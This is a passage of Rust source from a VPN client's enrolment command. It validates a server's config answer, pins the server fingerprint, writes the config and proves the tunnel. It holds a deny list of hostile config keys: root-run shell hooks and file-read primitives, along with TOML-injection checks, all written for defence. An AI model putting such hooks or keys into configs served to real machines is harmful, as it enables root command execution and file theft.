        &secret,
        address,
        endpoint,
        server_address,
    )
}

/// The six facts a client config may take from a server's enrolment answer.
///
/// Everything else the answer carries is dropped on the floor. This is the
/// extraction half of the round-3 resolution (docs/security-round3-resolution.md,
/// R1): the server is not trusted to write this machine's config, because a
/// config is not just network parameters — `[quick]` hooks are shell commands
/// vallum-quick executes as root, and seccomp/user/carrier/enrolment settings
/// are the server's own business, never a client's. Filtering was rejected
/// because a filter must notice everything dangerous forever and decays
/// silently as the schema grows; extraction cannot decay, because this list
/// is closed: a schema addition is safe by default until someone deliberately
/// adds it here.
#[derive(Debug)]
struct EnrolmentFacts {
    addresses: Vec<String>,
    server_line: String,
    endpoint: String,
    psk: Option<String>,
    dns: Vec<String>,
    shaping: Vec<toml::Value>,
}

/// Read the server's enrolment answer as a config, refuse anything the
/// client template never emits, and extract the six facts.
///
/// Two answers are distinguished. *Off-template* content — hooks, seccomp,
/// a second peer, a carrier — is a hostile-or-broken server and the join
/// refuses before anything is written: the operator must hear about it,
/// because an honest server never sends it. *Template* content is extracted
/// and re-rendered locally, so even the honest server's bytes never touch
/// the disk.
fn extract_enrolment_facts(server_text: &str) -> Result<EnrolmentFacts, Error> {
    // Strict parse, per the project's parser posture: what the client does
    // not understand, it refuses loudly. A newer honest server emitting a
    // field this client predates fails the join rather than silently
    // dropping the field — the remedy is a client upgrade, and the failure
    // says so.
    let parsed: vallum_config::Config = toml::from_str(server_text).map_err(|error| {
        Error::Precondition(format!(
            "the server's answer is not a config this client understands: {error}.\n\
             If the server runs a newer vallum than this machine, upgrade the client; \
             if not, treat the answer as hostile. Nothing was written."
        ))
    })?;
    let raw: toml::Value = toml::from_str(server_text).map_err(|error| {
        Error::Precondition(format!("the server's answer is not TOML: {error}"))
    })?;
    refuse_off_template_answer(&raw)?;

    let interface = &parsed.interface;
    let mut addresses = interface.addresses.clone();
    if let Some(single) = &interface.address {
        if !addresses.contains(single) {
            addresses.push(single.clone());
        }
    }
    if addresses.is_empty() {
        return Err(Error::Precondition(
            "the server's answer carries no interface addresses — a config that cannot \
             route is not an enrolment. Nothing was written."
                .to_owned(),
        ));
    }
    // The addresses are the one extracted value that is pure structure: they
    // must be real CIDRs, because everything downstream — widening, the
    // v4/v6 claim, quick's routes — assumes it.
    for address in &addresses {
        let valid = address.split_once('/').is_some_and(|(host, bits)| {
            host.parse::<std::net::IpAddr>().is_ok()
                && bits.parse::<u8>().is_ok_and(|bits| {
                    let max = if host.contains(':') { 128 } else { 32 };
                    bits <= max
                })
        });
        if !valid {
            return Err(Error::Precondition(format!(
                "the server's answer carries `{address}`, which is not a CIDR address. \
                 Nothing was written."
            )));
        }
    }

    let peer = parsed.peers.first().ok_or_else(|| {
        Error::Precondition(
            "the server's answer names no server peer. Nothing was written.".to_owned(),
        )
    })?;
    // The public line travels under `identity` on current templates; older
    // answers may carry `public_key`. Either is the same fact.
    let server_line = peer
        .identity
        .clone()
        .or_else(|| peer.public_key.clone())
        .ok_or_else(|| {
            Error::Precondition(
                "the server's answer names no server public line. Nothing was written.".to_owned(),
            )
        })?;
    validate_enrolment_server_line(&server_line)?;
    let endpoint = peer.endpoint.clone().ok_or_else(|| {
        Error::Precondition(
            "the server's answer names no endpoint — a server that cannot be reached \
             is not an enrolment. Nothing was written."
                .to_owned(),
        )
    })?;
    validate_enrolment_endpoint(&endpoint)?;
    for dns_ip in &parsed.quick.dns {
        if dns_ip.parse::<std::net::IpAddr>().is_err() {
            return Err(Error::Precondition(format!(
                "the server's answer carries DNS server `{dns_ip}`, which is not an IP address. \
                 Nothing was written."
            )));
        }
    }
    if let Some(psk) = &peer.preshared_key {
        if psk.len() != 64 || !psk.bytes().all(|b| b.is_ascii_hexdigit()) {
            return Err(Error::Precondition(
                "the server's answer carries a malformed preshared_key (expected 64 hex chars). \
                 Nothing was written."
                    .to_owned(),
            ));
        }
    }

    // Shaping entries round-trip as TOML values: they are parsed and clamped
    // machine specifications — never executable — so re-emitting them carries
    // no authority beyond what the schema already bounds. They are extracted
    // raw rather than re-typed because ShapingSpec is deserialize-only.
    let shaping = raw
        .get("peer")
        .and_then(|peers| peers.as_array())
        .and_then(|peers| peers.first())
        .and_then(|first| first.get("shaping"))
        .and_then(|shaping| shaping.as_array())
        .cloned()
        .unwrap_or_default();

    Ok(EnrolmentFacts {
        addresses,
        server_line,
        endpoint,
        psk: peer.preshared_key.clone(),
        dns: parsed.quick.dns.clone(),
        shaping,
    })
}

fn validate_no_toml_breakout(value: &str) -> bool {
    !value.is_empty()
        && !value
            .chars()
            .any(|c| c.is_control() || c.is_whitespace() || matches!(c, '"' | '\'' | '\\' | '#'))
}

fn validate_enrolment_server_line(line: &str) -> Result<(), Error> {
    let valid_hex = line.bytes().all(|b| b.is_ascii_hexdigit());
    let valid_prefix = line.starts_with("vallum1:");
    if validate_no_toml_breakout(line) && (valid_prefix || valid_hex) {
        Ok(())
    } else {
        Err(Error::Precondition(
            "the server's answer carries a malformed server public line. Nothing was written."
                .to_owned(),
        ))
    }
}

fn validate_enrolment_endpoint(endpoint: &str) -> Result<(), Error> {
    if !validate_no_toml_breakout(endpoint) {
        return Err(Error::Precondition(
            "the server's answer carries a malformed endpoint. Nothing was written.".to_owned(),
        ));
    }
    let Some((host, port_str)) = endpoint.rsplit_once(':') else {
        return Err(Error::Precondition(format!(
            "the server's answer carries endpoint `{endpoint}` without `:port`. Nothing was written."
        )));
    };
    let port_ok = port_str.parse::<u16>().is_ok_and(|p| p > 0);
    let host_ok = if let Some(inner) = host.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
        inner.parse::<std::net::Ipv6Addr>().is_ok()
    } else if host.parse::<std::net::Ipv4Addr>().is_ok() {
        true
    } else {
        !host.is_empty()
            && host
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-'))
    };
    if host_ok && port_ok {
        Ok(())
    } else {
        Err(Error::Precondition(format!(
            "the server's answer carries invalid endpoint `{endpoint}`. Nothing was written."
        )))
    }
}

/// Refuse an enrolment answer that carries what the client template never
/// emits.
///
/// The presence checks run on the raw TOML tree rather than the parsed
/// struct, because serde defaults erase the difference between "absent" and
/// "present but empty" — and presence is itself the signal. An honest server
/// renders from the same template this client does; none of these keys ever
/// appear in it.
fn refuse_off_template_answer(raw: &toml::Value) -> Result<(), Error> {
    let hostile = |what: &str| {
        Error::Precondition(format!(
            "the server's answer carries {what}, which no client config may carry.\n\
             An honest server never sends it: this server is hostile, compromised, or \
             broken. Nothing was written — do not enrol against it."
        ))
    };

    const ALLOWED_TOP: &[&str] = &["interface", "log", "quick", "peer"];
    const ALLOWED_INTERFACE: &[&str] = &[
        "name",
        "private_key",
        "address",
        "addresses",
        "listen",
        "control",
        "fwmark",
        "mtu",
        "outer_mtu",
    ];
    const ALLOWED_LOG: &[&str] = &["level"];
    const ALLOWED_QUICK: &[&str] = &["dns", "dns_domain", "table", "policy", "failure_policy"];
    const ALLOWED_PEER: &[&str] = &[
        "name",
        "public_key",
        "identity",
        "endpoint",
        "allowed_ips",
        "persistent_keepalive",
        "preshared_key",
        "pin_endpoint",
        "shaping",
    ];

    if let Some(quick) = raw.get("quick").and_then(|quick| quick.as_table()) {
        for hook in ["pre_up", "post_up", "pre_down", "post_down"] {
            if quick.contains_key(hook) {
                // The worst case the audit named: a hook is a shell command
                // vallum-quick executes as root. Presence alone convicts.
                return Err(hostile(&format!(
                    "a `[quick]` {hook} hook — shell commands run as root"
                )));
            }
        }
        for key in quick.keys() {
            if !ALLOWED_QUICK.contains(&key.as_str()) {
                return Err(hostile(&format!("off-template key `[quick].{key}`")));
            }
        }
    }
    if let Some(interface) = raw
        .get("interface")
        .and_then(|interface| interface.as_table())
    {
        for key in ["seccomp", "user", "group"] {
            if interface.contains_key(key) {
                return Err(hostile(&format!(
                    "`interface.{key}` — the daemon's privilege posture is the operator's \
                     business, never the server's"
                )));
            }
        }
        if interface.contains_key("carrier") {
            return Err(hostile(
                "`interface.carrier` — the carrier is this machine's network detail, \
                 never the server's to choose",
            ));
        }
        for key in ["forward", "client_isolation", "account_tenancy"] {
            if interface.contains_key(key) {
                return Err(hostile(&format!(
                    "`interface.{key}` — server-side forwarding policy has no meaning \
                     on a client"
                )));
            }
        }
        for key in interface.keys() {
            if !ALLOWED_INTERFACE.contains(&key.as_str()) {
                return Err(hostile(&format!("off-template key `[interface].{key}`")));
            }
        }
    }
    if let Some(log) = raw.get("log").and_then(|log| log.as_table()) {
        for key in log.keys() {
            if !ALLOWED_LOG.contains(&key.as_str()) {
                return Err(hostile(&format!("off-template key `[log].{key}`")));
            }
        }
    }
    if raw.get("enroll").is_some() {
        return Err(hostile(
            "an `[enroll]` section — a client does not answer enrolment requests",
        ));
    }
    if let Some(top) = raw.as_table() {
        for key in top.keys() {
            if !ALLOWED_TOP.contains(&key.as_str()) {
                return Err(hostile(&format!("off-template top-level key `{key}`")));
            }
        }
    }
    let peers = raw
        .get("peer")
        .and_then(|peers| peers.as_array())
        .map(|peers| peers.len())
        .unwrap_or(0);
    if peers != 1 {
        return Err(Error::Precondition(format!(
            "the server's answer carries {peers} peers; an enrolment carries exactly one — \
             the server itself. Nothing was written."
        )));
    }
    if let Some(peer) = raw
        .get("peer")
        .and_then(|peers| peers.as_array())
        .and_then(|peers| peers.first())
        .and_then(|first| first.as_table())
    {
        for key in [
            "preshared_key_file",
            "identity_file",
            "previous_identity_file",
        ] {
            if peer.contains_key(key) {
                return Err(hostile(&format!(
                    "`peer.{key}` — a file-read primitive pointed wherever the server chooses"
                )));
            }
        }
        for key in peer.keys() {
            if !ALLOWED_PEER.contains(&key.as_str()) {
                return Err(hostile(&format!("off-template key `[[peer]].{key}`")));
            }
        }
    }
    Ok(())
}

/// Render the client config locally from the extracted facts, through the
/// one template server and client share (`peer::client_config`).
///
/// The addresses arrive already widened by the server, so no tunnel networks
/// are passed — re-widening would be a no-op and empty networks are exactly
/// that. Shaping entries are appended as tables of the single peer; the
/// template renders the rest.
fn render_enrolment_config(name: &str, facts: &EnrolmentFacts) -> String {
    let mut rendered = crate::commands::peer::client_config(
        name,
        &facts.addresses,
        &[],
        &facts.server_line,
        &facts.endpoint,
        &facts.dns,
        facts.psk.as_deref(),
        None,
    );
    for entry in &facts.shaping {
        if let Ok(table) = toml::to_string(entry) {
            rendered.push_str("\n[[peer.shaping]]\n");
            rendered.push_str(&table);
        }
    }
    rendered
}

/// Show what the enrolment means before it is written — the effective-policy
/// display the audit found missing (R2-2's unfinished half). Silent consent
/// is how "is v6 actually in the tunnel" becomes invisible; the answer is
/// derived from the facts, not assumed.
fn display_enrolment_policy(facts: &EnrolmentFacts) {
    say!();
    say!("the enrolment, as this machine will run it:");
    say!("   addresses   {}", facts.addresses.join(", "));
    say!("   endpoint    {}", facts.endpoint);
    if facts.dns.is_empty() {
        say!("   dns         none — system resolvers unchanged");
    } else {
        say!("   dns         {}", facts.dns.join(", "));
    }
    let v6 = facts.addresses.iter().any(|address| address.contains(':'));
    say!(
        "   ipv6        {}in the tunnel",
        if v6 { "" } else { "not " }
    );
    if facts.shaping.is_empty() {
        say!("   shaping     none");
    } else {
        say!("   shaping     {} machine(s)", facts.shaping.len());
    }
    say!("   hooks       none — enrolment configs never carry shell hooks");
}

/// Write the enrolled config and its key, and either install the service
/// (as root) or say how to run it.
fn place_config(
    name: &str,
    config_text: &str,
    secret: &crate::keys::SecretFile,
    address: &str,
    endpoint: &str,
    server_address: Option<&str>,
) -> Result<(), Error> {
    let root = nix::unistd::Uid::effective().is_root();
    let directory = if root {
        crate::host::paths::config_dir().to_path_buf()
    } else {
        PathBuf::from(".")
    };
    place_config_in(
        name,
        config_text,
        secret,
        address,
        endpoint,
        server_address,
        &directory,
    )
}

/// `place_config` with the destination named, so a test can watch what lands
/// on disk without changing the process's working directory.
#[allow(clippy::too_many_arguments)]
fn place_config_in(
    name: &str,
    config_text: &str,
    secret: &crate::keys::SecretFile,
    address: &str,
    endpoint: &str,
    server_address: Option<&str>,
    directory: &Path,
) -> Result<(), Error> {
    let root = nix::unistd::Uid::effective().is_root();
    let directory = directory.to_path_buf();
    std::fs::create_dir_all(&directory).map_err(|source| Error::IoPath {
        action: "create",
        path: directory.clone(),
        source,
    })?;
    let key_path = directory.join(format!("{name}.key"));
    let config_path = directory.join(format!("{name}.toml"));
    // A `join --key` may name a key already at its destination (the operator
    // keygen'd straight into the config dir). The server enrolled the peer
    // and spent the single-use invite before this point, so an overwrite
    // refusal here would strand a successful enrolment. Placing the identical
    // key again is a no-op; a *different* existing key still refuses.
    let existing = std::fs::read_to_string(&key_path).ok();
    if existing.as_deref() != Some(crate::keys::render_secret(secret).as_str()) {
        crate::keys::save_secret(&key_path, secret)?;
    }
    // The server is not trusted to write this machine's config. Its answer is
    // parsed, refused if it carries what no client config may carry, and the
    // six facts are extracted and re-rendered locally — the bytes the server
    // sent never touch the disk. (docs/security-round3-resolution.md, R1)
    let facts = extract_enrolment_facts(config_text)?;
    let rendered = render_enrolment_config(name, &facts);
    let rendered_raw: toml::Value = toml::from_str(&rendered).map_err(|error| {
        Error::Precondition(format!("rendered config is not valid TOML: {error}"))
    })?;
    refuse_off_template_answer(&rendered_raw)?;
    let _: vallum_config::Config = toml::from_str(&rendered).map_err(|error| {
        Error::Precondition(format!("rendered config fails schema check: {error}"))
    })?;
    display_enrolment_policy(&facts);
    // `fwmark` is this machine's routing detail: a server released before the
    // field existed hands back a config that would refuse to attach.
    let mut config_text = vallum_config::with_local_fwmark(&rendered);
    // The server named the key after the PEER; the file is named after this
    // machine's `--name`. Without this the config points at a key that is not
    // there, and the tunnel refuses to start with a file-not-found.
    config_text = vallum_config::with_local_private_key(&config_text, &format!("{name}.key"));

    // A desk enrolment carries the account number in the environment
    // (VALLUM_ACCOUNT, set by vallum-uri) — never argv, where `ps` shows it.
    // It lands in the sealed config under [account], in the key's custody.
    if let Some(account) = std::env::var_os("VALLUM_ACCOUNT") {
        let account = account.to_string_lossy();
        if !vallum_config::valid_account_token(&account) {
            return Err(Error::Usage(
                "VALLUM_ACCOUNT is the desk's account number — 32 or 64 lowercase hex".to_owned(),
            ));
        }
        config_text = vallum_config::with_account_token(&config_text, &account);
    }

    // The desk origin the URI carried (VALLUM_DESK_ENDPOINT, set by
    // vallum-uri from `desk=`) lands beside the token, so `vallum account`
    // knows which desk to ask — and shows it before the token leaves
    // (ADR-0046). Absent for a desk-less enrolment; the config parses
    // either way.
    if let Some(desk) = std::env::var_os("VALLUM_DESK_ENDPOINT") {
        let desk = desk.to_string_lossy();
        crate::commands::account::parse_desk_endpoint(&desk)
            .map_err(|error| Error::Usage(format!("VALLUM_DESK_ENDPOINT: {error}")))?;
        config_text = vallum_config::with_account_endpoint(&config_text, &desk);
    }

    // Probe path MTU to the server endpoint. If a reduced-MTU link (PPPoE, DS-Lite)
    // is measured, configure `interface.outer_mtu` so large payloads do not hang.
    if !endpoint.is_empty() && endpoint != "?" {
        if let Some(measured) = crate::net::probe_path_mtu_host(endpoint) {
            if measured < crate::config::DEFAULT_OUTER_MTU {
                say!("   ok    path MTU to {endpoint} measured as {measured} bytes (configured interface.outer_mtu = {measured})");
                config_text = vallum_config::with_outer_mtu(&config_text, measured);
            }
        }
    }

    crate::keys::write_private(&config_path, config_text.as_bytes())?;

    say!();
    say!("enrolled `{name}` — {address}, through {endpoint}");
    say!("   config     {}", config_path.display());
    say!("   key        {} (this machine only)", key_path.display());
    if root && config_path.starts_with(crate::host::paths::config_dir()) {
        crate::commands::server::install_service(name, false)?;
        prove_tunnel(name, &config_path, server_address);
        say!("Check it with `vallum doctor`, then watch it with `vallum tui`.");
    } else {
        say!(
            "Run it with `sudo vallum run --config {}`.",
            config_path.display()
        );
    }
    Ok(())
}

/// Prove the tunnel actually carries traffic, rather than trusting that a
/// config was written.
///
/// Three separate failures in this project's dogfooding all ended in
/// "enrolled" followed by "no internet": a unit that could not exec, a config
/// root could not read, and a default route into a dead interface. None of
/// them were visible at the moment of enrolment. So enrolment finishes here:
/// a real handshake, and a real packet, or a named reason why not.
fn prove_tunnel(name: &str, config: &Path, server_address: Option<&str>) {
    let socket = vallum_config::Config::load(config)
        .ok()
        .and_then(|cfg| cfg.interface.control)
        .unwrap_or_else(|| vallum_config::socket_path(name));
    say!();
    say!("proving the tunnel…");
    // Longer than the 25 s keepalive: nothing else makes a fresh client dial.
    // It has no route to the server's tunnel address yet (its own address is a
    // /32), so a ping cannot be the trigger, and a 15 s window ended before the
    // first keepalive ever fired — a working enrolment reported "no handshake"
    // (2026-11-11, found by enrolling from a clean container).
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(35);
    let mut handshaked = false;
    while std::time::Instant::now() < deadline {
        if let Ok(response) = crate::control::request(&socket, "get=1\n") {
            if handshake_seen(&response) {
                handshaked = true;
                break;
            }
        }
        std::thread::sleep(std::time::Duration::from_millis(300));
    }
    if !handshaked {
        say!("   fail  no handshake within 35s");
        say!("         likely causes, in order:");
        say!("           · UDP 51820 is filtered on the server (firewall, provider)");
        say!("           · the server's daemon has not applied this peer yet");
        say!("           · the endpoint in this config is not reachable from here");
        say!("           · the server's daemon is not running");
        say!(
            "         `vallum doctor --config {}` checks all three.",
            config.display()
        );
        return;
    }
    say!("   ok    handshake with the server");
    let Some(address) = server_address else {
        return;
    };
    let status = std::process::Command::new("ping")
        .args(["-c", "2", "-W", "1", address])
        .output();
    match status {
        Ok(output) if output.status.success() => say!("   ok    ping {address} (2/2)"),
        Ok(output) => {
            let lost = String::from_utf8_lossy(&output.stdout)
                .lines()
                .find(|line| line.contains("packet loss"))
                .unwrap_or("no reply")
                .to_owned();
            say!("   warn  handshake ok, but ping {address} failed: {lost}");
            say!("         the server may not route its own tunnel address, or ICMP");
            say!("         is filtered; a TCP check through the tunnel settles it.");
        }
        Err(_) => say!("   skip  ping is not installed; handshake is the proof"),
    }
}

/// Whether any peer has completed a handshake, read from the UAPI `get`.
fn handshake_seen(response: &str) -> bool {
    response.lines().any(|line| {
        line.strip_prefix("last_handshake_time_sec=")
            .and_then(|value| value.trim().parse::<u64>().ok())
            .is_some_and(|seconds| seconds > 0)
    })
}

/// Whether this enrolment must say that it is not checking the server's
/// identity.
///
/// A join ticket carries the server's fingerprint, so the ticket path always
/// checks it. The legacy `host:port` path has no fingerprint to check unless
/// one is given with `--expect`, and it used to accept whichever server
/// answered without saying so.
fn warns_about_identity(expect: Option<&str>, ticket_fingerprint: &str) -> bool {
    expect.is_none() && ticket_fingerprint.is_empty()
}

/// The join ticket to enrol with.
///
/// `-` reads it from stdin, which keeps the single-use token inside it out of
/// argv and out of the shell's history. The recommended command used to put
/// the ticket on the command line, where `ps` shows it to every user on the
/// host - and the ticket is the one thing that must not be shared.
/// The stdin advice the argv-exposure warning prints. The shape depends on
/// which command the operator typed: the dedicated enrolment command takes
/// the ticket as its positional argument, setup takes it behind `--join`.
fn stdin_advice(via_join_command: bool) -> &'static str {
    if via_join_command {
        "vallum join -"
    } else {
        "vallum setup --join -"
    }
}

fn read_ticket_arg(arg: &str, stdin: impl std::io::BufRead, advice: &str) -> Result<String, Error> {
    if arg != "-" {
        // Only a ticket carries the secret. The legacy `host:port` argument
        // does not, so warning about it would be noise about nothing.
        if crate::enroll::is_join_ticket(arg) {
            say!("note: a ticket passed as an argument is visible in `ps` and stays in");
            say!("      shell history; `{advice}` reads it from stdin instead");
        }
        return unwrap_join_uri(arg);
    }
    let ticket = read_token_arg(Some("-"), stdin)?;
    if ticket.is_empty() {
        return Err(Error::Usage(
            "no ticket on stdin: paste the `vallum1-join:…` line".to_owned(),
        ));
    }
    unwrap_join_uri(&ticket)
}

/// A `vallum://join?ticket=…[&account=…][&desk=…]` URI is the desk's own
/// envelope — its connect links and buttons emit that shape, and a pasted
/// one lands here whenever vallum-uri's .desktop handler is not in the
/// path. The ticket comes out of the envelope; `account`/`desk` take the
/// same env channel vallum-uri sets (ADR-0046/0047), so the config records
/// the same account either way.
fn unwrap_join_uri(text: &str) -> Result<String, Error> {
    if text.starts_with("vallum://") && !text.starts_with("vallum://join?") {
        return Err(Error::Usage(
            "that is a vallum:// link but not a join link — pass the \
             `vallum://join?ticket=…` URI or the raw `vallum1-join:…` ticket"
                .to_owned(),
        ));
    }
    let Some(query) = text.strip_prefix("vallum://join?") else {
        return Ok(text.to_owned());
    };
    let mut ticket = String::new();
    for pair in query.split('&') {
        let Some((key, raw)) = pair.split_once('=') else {
            continue;
        };
        let value = percent_decode(raw)?;
        match key {
            "ticket" => ticket = value,
            "account" => {
                if !vallum_config::valid_account_token(&value) {
                    return Err(Error::Usage(
                        "the account number is 32 or 64 lowercase hex characters".to_owned(),
                    ));
                }
                std::env::set_var("VALLUM_ACCOUNT", &value);
            }
            "desk" => {
                crate::commands::account::parse_desk_endpoint(&value)?;
                std::env::set_var("VALLUM_DESK_ENDPOINT", &value);
            }
            _ => {}
        }
    }
    if ticket.is_empty() {
        return Err(Error::Usage(
            "a vallum://join URI carries a `ticket` parameter — this one has none".to_owned(),
        ));
    }
    Ok(ticket)
}

/// The `ticket=…`/`desk=…` values arrive percent-encoded: the ticket's `/`
/// and `:` are escaped inside the URI. `+` means space under form encoding;
/// the desk emits `%20`, but a link copied through a form-aware tool can
/// carry it.
fn percent_decode(raw: &str) -> Result<String, Error> {
    let bytes = raw.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        match bytes[i] {
            b'%' => {
                let hex = raw
                    .get(i + 1..i + 3)
                    .ok_or_else(|| Error::Usage("a truncated %-escape in the URI".to_owned()))?;
                out.push(
                    u8::from_str_radix(hex, 16)
                        .map_err(|_| Error::Usage(format!("a bad %-escape `%{hex}` in the URI")))?,
                );
                i += 3;
            }
            b'+' => {
                out.push(b' ');
                i += 1;
            }
            byte => {
                out.push(byte);
                i += 1;
            }
        }
    }
    String::from_utf8(out).map_err(|_| Error::Usage("the URI is not UTF-8".to_owned()))
}

/// Resolve `--token`: `-` reads a line from `stdin` so the token stays out of
/// shell history and `ps`; a literal token warns and returns it.
fn read_token_arg(arg: Option<&str>, mut stdin: impl std::io::BufRead) -> Result<String, Error> {
    match arg {
        Some("-") => {
            let mut line = String::new();
            stdin
                .read_line(&mut line)
                .map_err(|error| Error::Usage(format!("reading the token: {error}")))?;
            Ok(line.trim().to_owned())
        }
        Some(token) => {
            say!("note: a token passed as an argument is visible in `ps` and stays in");
            say!("      shell history; `--token -` reads it from stdin instead");
            Ok(token.to_owned())
        }
        None => Ok(String::new()),
    }
}

/// The identity a join presents to the responder: the device's own key when
/// `--key` names one (a pinned invite, ADR-0047 — the responder accepts only
/// the key the invite was bound to), else a fresh key generated here. Either
/// way the private half stays on this machine; the returned secret is what
/// `place_config` writes beside the new config.
fn join_identity(
    key: Option<&Path>,
    allow_insecure: bool,
    mint_suite: &str,
) -> Result<(crate::keys::SecretFile, String), Error> {
    let secret = match key {
        Some(path) => {
            // Reading the key at all is the exposure, so the mode is checked
            // before the file is read — the same rule `pubkey` and `run` keep.
            if let Some(warning) = crate::keys::check_permissions(path, allow_insecure)? {
                eprintln!(
                    "vallum: warning: {warning} (allowed by --allow-insecure-key-permissions)"
                );
            }
            crate::keys::load_secret(path)?
        }
        None => {
            let suite_id = crate::commands::keys::parse_suite(mint_suite)?;
            crate::keys::new_secret(suite_id, false, crate::entropy::seed())
        }
    };
    let suite = SdkSuite::from_id(secret.suite).map_err(|error| Error::Suite(error.to_string()))?;
    let identity = crate::keys::identity(&suite, &secret)?;
    let public_line = crate::keys::encode_public(secret.suite, &identity.to_peer());
    Ok((secret, public_line))
}

/// Enrol with a single-use token — transport B, for machines that cannot SSH.
///
/// `server` is either the `vallum1-join:…` ticket `peer invite` prints, or a
/// bare `host:port` alongside `--invite-id`/`--token`/`--expect` (the form
/// invites printed before tickets existed — kept working).
fn as_join(server: &str, args: &SetupArgs) -> Result<(), Error> {
    let ticket;
    let server = if crate::enroll::is_join_ticket(server) {
        if args.token.is_some() || args.invite_id.is_some() || args.expect.is_some() {
            return Err(Error::Usage(
                "a join ticket already carries the id, token, and fingerprint — \
                 drop --invite-id/--token/--expect"
                    .to_owned(),
            ));
        }
        ticket = crate::enroll::JoinTicket::parse(server)?;
        ticket.server.clone()
    } else {
        ticket = crate::enroll::JoinTicket {
            server: server.to_owned(),
            name: String::new(),
            invite_id: args.invite_id.clone().ok_or_else(|| {
                Error::Usage(
                    "--invite-id is needed: `vallum peer invite` prints the whole command"
                        .to_owned(),
                )
            })?,
            token: crate::enroll::Token::parse(&read_token_arg(
                args.token.as_deref(),
                std::io::stdin().lock(),
            )?)?,
            fingerprint: args.expect.clone().unwrap_or_default(),
            suites_hint: None,
        };
        server.to_owned()
    };
    let server = server.as_str();
    let name = args
        .name
        .clone()
        .or_else(|| (!ticket.name.is_empty()).then(|| ticket.name.clone()))
        .or_else(hostname)
        .unwrap_or_else(|| "client".to_owned());
    let expect = args
        .expect
        .clone()
        .or_else(|| (!ticket.fingerprint.is_empty()).then(|| ticket.fingerprint.clone()));
    if warns_about_identity(expect.as_deref(), &ticket.fingerprint) {
        // The ticket form always carries the server's fingerprint, so this is
        // only reachable on the legacy `host:port` path. It used to say
        // nothing at all: the client accepted whichever server answered, and
        // sent it the single-use token.
        say!("warning: this enrolment does not check the server's identity.");
        say!("         the client accepts whichever server answers {server}, and the");
        say!("         single-use token is sent to it. Pass --expect <fingerprint> to be");
        say!("         sure you reached the server you meant.");
    }
    if args.dry_run {
        match &args.key {
            Some(path) => say!(
                "would enrol `{name}` at {server} with the key {}",
                path.display()
            ),
            None => say!("would generate a key here and ask {server} to enrol `{name}`"),
        }
        say!("   the token proves the server invited this machine; no secrets travel");
        return Ok(());
    }

    let (secret, public_line) = join_identity(
        args.key.as_deref(),
        args.allow_insecure_key_permissions,
        &args.suite,
    )?;
    match &args.key {
        Some(path) => say!(
            "using the key at {}; the private half does not leave this machine",
            path.display()
        ),
        None => say!("generated a key here; the private half does not leave this machine"),
    }
    say!("asking {server} to enrol `{name}`…");

    let answer = if let Some(front_url) = args.front_url.as_deref() {
        crate::enroll::join_via_front(
            front_url,
            args.front_host.as_deref(),
            &ticket.token,
            &ticket.invite_id,
            &name,
            &public_line,
        )?
    } else {
        crate::enroll::join(
            server,
            &ticket.token,
            &ticket.invite_id,
            &name,
            &public_line,
            ticket.suites_hint,
        )?
    };
    let report: serde_json::Value = serde_json::from_str(&answer)
        .map_err(|error| Error::Usage(format!("the server's answer was not JSON: {error}")))?;
    let config_text = report
        .get("config")
        .and_then(|config| config.as_str())
        .ok_or_else(|| Error::Usage("the server's answer had no config".to_owned()))?;
    let address = report
        .get("address")
        .and_then(|address| address.as_str())
        .unwrap_or("?");
    let endpoint = report
        .get("endpoint")
        .and_then(|endpoint| endpoint.as_str())
        .unwrap_or(server);
    let server_address = report
        .get("server_address")
        .and_then(|address| address.as_str());
    // Before anything is written: is this the server the invite named?
    if let Some(expect) = &expect {
        let server_line = config_text
            .lines()
            .find_map(|line| line.trim().strip_prefix("public_key = \""))
            .and_then(|rest| rest.split('"').next())
            .ok_or_else(|| {
                Error::Usage("the answer had no server public line to check".to_owned())
            })?;
        let got = crate::keys::fingerprint(server_line);
        if !got.eq_ignore_ascii_case(expect.trim()) {
            return Err(Error::Precondition(format!(
                "this is not the server the invite named.\n\
                 \x20 expected {}\n\
                 \x20 answered {}\n\
                 Nothing was written. If the server was rebuilt, mint a new invite; \
                 if not, treat this as an attack.",
                expect.trim(),
                got
            )));
        }
        say!("   ok    server fingerprint {got}");
    }
    place_config(
        &name,
        config_text,
        &secret,
        address,
        endpoint,
        server_address,
    )
}

/// An already-enrolled config: `<name>.toml` whose `<name>.key` also exists,
/// checked under the system config directory and the working directory.
/// Either alone is not an enrolment — a config with a missing key would only
/// have setup tried again anyway, and a bare key could be anything.
fn existing_enrolment(name: &str, config_dir: &Path) -> Option<PathBuf> {
    [
        config_dir.join(format!("{name}.toml")),
        PathBuf::from(format!("{name}.toml")),
    ]
    .into_iter()
    .find(|path| path.is_file() && path.with_extension("key").is_file())
}

/// Finish a machine that is already enrolled: install the service, or say how
/// to run it.
fn start_existing(config: &std::path::Path, name: &str) -> Result<(), Error> {
    let root = nix::unistd::Uid::effective().is_root();
    let in_etc = config.starts_with(crate::host::paths::config_dir());
    if root && in_etc {
        crate::commands::server::install_service(name, false)?;
        say!("Check it with `vallum doctor`, then watch it with `vallum tui`.");
        return Ok(());
    }
    if root && !in_etc {
        // The unit reads /etc/vallum/<name>.toml, so move it there.
        let target = crate::host::paths::config_dir().join(format!("{name}.toml"));
        let key = config.with_extension("key");
        let key_target = crate::host::paths::config_dir().join(format!("{name}.key"));
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent).map_err(|source| Error::IoPath {
                action: "create",
                path: parent.to_path_buf(),
                source,
            })?;
        }
        std::fs::rename(config, &target).map_err(|source| Error::IoPath {
            action: "move the config",
            path: config.to_path_buf(),
            source,
        })?;
        std::fs::rename(&key, &key_target).map_err(|source| Error::IoPath {
            action: "move the key",
            path: key,
            source,
        })?;
        // The units drop capabilities, which means root loses CAP_DAC_OVERRIDE
        // and cannot read a 0600 file owned by anyone else. A file moved in
        // from a user's directory keeps its owner, so hand it to root.
        for path in [&target, &key_target] {
            let _ = std::os::unix::fs::chown(path, Some(0), Some(0));
        }
        say!("moved it to {}", target.display());
        crate::commands::server::install_service(name, false)?;
        return Ok(());
    }
    say!(
        "Run it with `sudo vallum run --config {}`,",
        config.display()
    );
    say!("or re-run this with sudo to install it as a service.");
    Ok(())
}

/// This machine's short hostname, for naming the device on the server.
fn hostname() -> Option<String> {
    std::fs::read_to_string("/proc/sys/kernel/hostname")
        .ok()
        .map(|name| name.trim().to_owned())
